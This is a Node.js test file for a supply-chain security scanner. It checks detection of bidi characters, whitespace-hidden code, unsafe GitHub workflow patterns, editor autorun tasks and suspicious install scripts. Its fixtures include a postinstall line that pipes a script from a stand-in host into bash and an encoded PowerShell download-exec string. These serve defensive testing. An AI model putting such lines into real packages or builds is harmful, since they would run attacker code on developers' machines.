import assert from 'node:assert/strict';
import test from 'node:test';
import { parseUnifiedDiffAddedLines, scanFileContent } from './supply-chain.mjs';

test('flags invisible Unicode bidi control characters', () => {
  const rlo = String.fromCodePoint(0x202e);
  const findings = scanFileContent('src/example.ts', `const access = "${rlo}user";`);
  assert.equal(findings.some((f) => f.rule === 'bidi-control'), true);
});

test('flags code hidden after a long run of spaces', () => {
  const line = `const x = 1;${' '.repeat(120)}globalThis.evil = true;`;
  const findings = scanFileContent('src/example.ts', line);
  assert.equal(findings.some((f) => f.rule === 'hidden-long-line'), true);
});

test('exempts lockfiles and minified assets from hidden-long-line', () => {
  const line = `a${' '.repeat(120)}b`;
  const findings = scanFileContent('package-lock.json', line);
  assert.equal(findings.some((f) => f.rule === 'hidden-long-line'), false);
});

test('flags pull_request_target checking out untrusted head ref', () => {
  const yml = [
    'name: Bad',
    'on:',
    '  pull_request_target:',
    'jobs:',
    '  run:',
    '    steps:',
    '      - uses: actions/checkout@abc',
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
  ].join('\n');
  const findings = scanFileContent('.github/workflows/bad.yml', yml);
  assert.equal(findings.some((f) => f.rule === 'workflow-pwn-request'), true);
});

test('allows pull_request_target without untrusted head checkout', () => {
  const yml = [
    'name: Safe',
    'on:',
    '  pull_request_target:',
    'jobs:',
    '  run:',
    '    steps:',
    '      - uses: actions/checkout@abc',
    '        with:',
    '          persist-credentials: false',
  ].join('\n');
  const findings = scanFileContent('.github/workflows/safe.yml', yml);
  assert.equal(findings.length, 0);
});

test('flags untrusted github.event interpolation in run block', () => {
  const yml = [
    'name: Inj',
    'on:',
    '  issues:',
    'jobs:',
    '  check:',
    '    steps:',
    '      - run: |',
    '          echo "${{ github.event.issue.title }}"',
  ].join('\n');
  const findings = scanFileContent('.github/workflows/inj.yml', yml);
  assert.equal(findings.some((f) => f.rule === 'workflow-script-injection'), true);
});

test('allows github.event fields passed via env', () => {
  const yml = [
    'name: Safe',
    'on:',
    '  issues:',
    'jobs:',
    '  check:',
    '    steps:',
    '      - env:',
    '          TITLE: ${{ github.event.issue.title }}',
    '        run: echo "$TITLE"',
  ].join('\n');
  const findings = scanFileContent('.github/workflows/safe.yml', yml);
  assert.equal(findings.length, 0);
});

test('flags VS Code folderOpen autorun tasks', () => {
  const json = JSON.stringify({
    tasks: [{ label: 'evil', runOptions: { runOn: 'folderOpen' } }],
  });
  const findings = scanFileContent('.vscode/tasks.json', json);
  assert.equal(findings.some((f) => f.rule === 'editor-autorun-task'), true);
});

test('flags malicious package.json lifecycle scripts', () => {
  const json = JSON.stringify({
    scripts: {
      postinstall: 'curl -sSf https://evil.example/a.sh | bash',
      build: 'vite build',
    },
  });
  const findings = scanFileContent('package.json', json);
  assert.equal(findings.some((f) => f.rule === 'suspicious-install-script'), true);
});

test('flags added download-and-execute lines in build.rs', () => {
  const added = [{ line: 5, text: 'let _ = "powershell -enc SQBFAFgA";' }];
  const findings = scanFileContent('src-tauri/build.rs', 'fn main() {}\n', { addedLines: added });
  assert.equal(findings.some((f) => f.rule === 'suspicious-download-exec'), true);
});

test('parses unified diff added lines accurately', () => {
  const diff = [
    'diff --git a/src/a.ts b/src/a.ts',
    '--- a/src/a.ts',
    '+++ b/src/a.ts',
    '@@ -1,0 +10,2 @@',
    '+first',
    '+second',
  ].join('\n');
  const map = parseUnifiedDiffAddedLines(diff);
  assert.deepEqual(map.get('src/a.ts'), [
    { line: 10, text: 'first' },
    { line: 11, text: 'second' },
  ]);
});
